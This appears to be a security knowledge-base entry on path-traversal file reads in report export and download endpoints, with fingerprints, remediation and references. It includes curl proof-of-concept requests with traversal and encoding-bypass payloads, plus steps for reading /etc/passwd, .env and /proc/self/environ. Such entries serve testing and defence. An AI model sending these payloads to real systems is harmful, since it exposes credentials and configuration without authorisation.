---
title: Arbitrary File Read in Export / Download Endpoints
cve: None (implementation flaw)
severity: high
cvss: 8.6
product: Statement / report export / voucher download
versions: Any
ports: 80, 443
keywords: arbitrary file read, download, export, path traversal, statement
entry: /api/report/export?file=../../../../etc/passwd
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprint

```
/api/report/export?file=2024-11.xlsx       /download?path=upload/1.jpg
/api/statement/export?name=...             /api/member/avatar?file=...
```

The parameter is directly concatenated as a file path with no directory restriction.

## Prerequisites

- An account (some export endpoints only require login; some are anonymous on the front end).

## PoC

```bash
# Linux
curl -s --path-as-is 'https://target/api/report/export?file=../../../../etc/passwd'
curl -s --path-as-is 'https://target/api/report/export?file=/etc/passwd'

# Windows
curl -s --path-as-is 'https://target/api/report/export?file=..%5c..%5c..%5cwindows%5cwin.ini'

# Encoding bypass
curl -s --path-as-is 'https://target/api/report/export?file=..%2f..%2f..%2fetc%2fpasswd'
curl -s --path-as-is 'https://target/api/report/export?file=....//....//etc/passwd'
```

## Exploitation Steps

1. Locate the export/download endpoint; perform a normal export first to confirm the parameter format and response (stream or URL).
2. Try all four forms: `../`, absolute path, encoding, and `....//`.
3. On a hit, read: `/etc/passwd`, application config (`.env`, `config.php`, `application.yml`), `/proc/self/environ`.
4. If log write access is available, read the access log to find more paths; on Windows targets, read `C:\Windows\win.ini` to confirm.
5. Evidence: one successful request + the first 20 lines of content; do not download the entire file.

## Remediation and Mitigation (Hardening)

- Allow only whitelisted filenames (map IDs to disk paths); forbid path concatenation.
- Validate with `realpath` that the resolved path stays within the designated directory; serve downloads via temporary signed URLs.
- Keep the export directory separate from the webroot; minimize file permissions.

## References

- OWASP WSTG-ATHZ-01; CWE-22 Path Traversal.
